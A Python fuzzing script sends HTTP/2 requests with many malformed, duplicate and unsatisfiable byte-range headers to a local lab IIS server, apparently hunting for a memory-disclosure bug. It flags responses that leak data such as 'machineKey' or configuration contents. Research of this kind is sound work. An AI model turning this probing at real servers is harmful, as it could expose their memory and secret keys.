"""Multi-header / high-count range fuzzing against the lab vehicle."""
import sys, random
sys.path.insert(0, "/home/machine/Downloads/iis2bleed")
import iis2bleed_core as core

HOST, PORT, VEH = "127.0.0.1", 18443, "/iis2bleed/vehicle.bin"

def classify(vehicle, status, hdr, body):
    parts = core.parse_byte_ranges(body, hdr.get("content-type"))
    anomalies = []
    for p in parts or []:
        rng, data = p.range, p.data
        if rng is None:
            anomalies.append("NO-RANGE")
            continue
        start, end, total = rng
        if end < start:
            anomalies.append(f"WRAPPED {start}-{end} len={len(data)}")
        expected = vehicle[start:end + 1] if start < len(vehicle) else b""
        if data != expected:
            anomalies.append(f"MISMATCH {start}-{end} got={len(data)} exp={len(expected)}")
        if b"machineKey" in data or b"<configuration" in data or b"IIS2BLEED" in data:
            anomalies.append("SECRET")
    return parts, anomalies

def main():
    cli = core.H2Session(HOST, PORT, tls=True, timeout=20.0, insecure=True,
                       max_body=8 * 1024 * 1024)
    try:
        st, hdr, vehicle = cli.get(VEH)
        size = len(vehicle)
        for _ in range(3):
            cli.get(VEH)
        print(f"vehicle {size}B")

        tests = []
        # duplicate range header fields
        tests.append(("2 header fields unsat,sat", [("range", f"bytes={size}-"), ("range", "bytes=256-")]))
        tests.append(("2 header fields sat,unsat", [("range", "bytes=256-"), ("range", f"bytes={size}-")]))
        tests.append(("2 header fields sat,sat", [("range", "bytes=0-15"), ("range", "bytes=100-115")]))
        tests.append(("3 header fields sat,unsat,sat", [("range", "bytes=0-15"), ("range", f"bytes={size}-"), ("range", "bytes=100-115")]))
        # many ranges
        for count in (5, 10, 16, 17, 32, 33, 64, 65):
            ranges = ",".join(f"{i*100}-{i*100+50}" for i in range(count))
            tests.append((f"{count} sat", [("range", f"bytes={ranges}")]))
            ranges2 = ",".join(([f"{size}-"] + [f"{i*100}-{i*100+50}" for i in range(count)]))
            tests.append((f"1 unsat + {count} sat", [("range", f"bytes={ranges2}")]))
            ranges3 = ",".join(([f"{i*100}-{i*100+50}" for i in range(count)] + [f"{size}-"]))
            tests.append((f"{count} sat + 1 unsat", [("range", f"bytes={ranges3}")]))
        # overlapping / duplicate ranges
        tests.append(("dup sat range x2", [("range", "bytes=0-255,0-255")]))
        tests.append(("overlap sat", [("range", "bytes=0-1000,500-1500")]))
        tests.append(("dup + unsat + dup", [("range", f"bytes=0-255,{size}-,0-255")]))
        # unsat in every position of a 5-range list
        for pos in range(5):
            rr = [f"{i*1000}-{i*1000+999}" for i in range(5)]
            rr[pos] = f"{size}-"
            tests.append((f"5 ranges unsat@{pos}", [("range", "bytes=" + ",".join(rr))]))
        # suffix + unsat
        tests.append(("suffix+unsat", [("range", f"bytes=-256,{size}-")]))
        tests.append(("unsat+suffix", [("range", f"bytes={size}-,-256")]))
        # if-range variants
        tests.append(("if-range sat+unsat", [("range", f"bytes=256-,{size}-"),
                                             ("if-range", '"cefa9afca08bdd1:0"')]))

        random.seed(7)
        for trial in range(40):
            k = random.randint(2, 6)
            rr = []
            for _ in range(k):
                if random.random() < 0.35:
                    rr.append(f"{size}-")
                else:
                    s = random.randint(0, size - 2)
                    e = min(size - 1, s + random.randint(0, 5000))
                    rr.append(f"{s}-{e}")
            tests.append((f"rand{trial}", [("range", "bytes=" + ",".join(rr))]))

        for name, hdrs in tests:
            try:
                st, hdr, body = cli.get(VEH, hdrs)
            except Exception as e:
                print(f"[{name}] EXC {e}")
                continue
            parts, anomalies = classify(vehicle, st, hdr, body)
            flag = "  <<< " + "; ".join(anomalies) if anomalies else ""
            print(f"[{name}] {st} parts={len(parts) if parts is not None else '-'}{flag}")
    finally:
        cli.close()

main()
